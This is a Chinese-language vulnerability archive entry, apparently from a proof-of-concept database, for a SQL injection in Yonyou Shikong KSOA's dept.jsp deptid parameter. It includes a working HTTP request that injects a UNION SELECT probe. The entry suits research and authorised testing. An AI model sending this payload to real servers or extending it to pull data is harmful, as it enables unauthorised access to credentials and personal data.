---
title: 用友时空 KSOA common/dept.jsp SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 用友
product: 用友时空KSOA
published: '2025-11-28'
poc: Public
language: http
source: https://gobysec.net/updates#Yonyou
biupoc_url: https://poc.biu.life/ti/qp-rDezUV-S7Zxw1exJMTH93Jo2F5pAqCyzJMj_nPSb9Y3Lv4XV_GCHnLaeOEabKVNXeTs7hkCemgDkYX5vLecDt3b1mVQ7iwEx1qV4
references:
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://zhuanlan.zhihu.com/p/658151338
- https://blog.csdn.net/weixin_43981050/article/details/133267444
- https://blog.csdn.net/xiaofengdada/article/details/133418835
- https://www.cnblogs.com/fengzun/articles/18335753
- https://cn-sec.com/archives/2713840.html
---

# 用友时空 KSOA common/dept.jsp SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qp-rDezUV-S7Zxw1exJMTH93Jo2F5pAqCyzJMj_nPSb9Y3Lv4XV_GCHnLaeOEabKVNXeTs7hkCemgDkYX5vLecDt3b1mVQ7iwEx1qV4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：用友时空KSOA
- **收录日期**：2025-11-28
- **PoC 状态**：Public

## 描述

用友时空 KSOA 是一款企业级应用性能管理（APM）软件，旨在为企业提供应用程序的性能监测和管理服务，帮助企业及时识别和解决应用程序的性能问题，提升应用程序的质量和稳定性。该软件在 dept.jsp 文件的参数 deptid 处存在 SQL 注入漏洞，攻击者可以利用该漏洞获取数据库中的信息，例如管理员后台密码、用户个人信息等，甚至可能在高权限情况下进一步控制服务器。

## PoC

```http
GET /common/dept.jsp?deptid=1'+UNION+ALL+SELECT+60%2Csys.fn_sqlvarbasetostr(HASHBYTES('MD5'%2C'999999999'))--+ HTTP/1.1
```

独立文件：[`pocs/2025/2025_用友时空-ksoa-common-dept-jsp-sql-注入漏洞.http`](../../pocs/2025/2025_用友时空-ksoa-common-dept-jsp-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Yonyou
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://zhuanlan.zhihu.com/p/658151338
- https://blog.csdn.net/weixin_43981050/article/details/133267444
- https://blog.csdn.net/xiaofengdada/article/details/133418835
- https://www.cnblogs.com/fengzun/articles/18335753
- https://cn-sec.com/archives/2713840.html
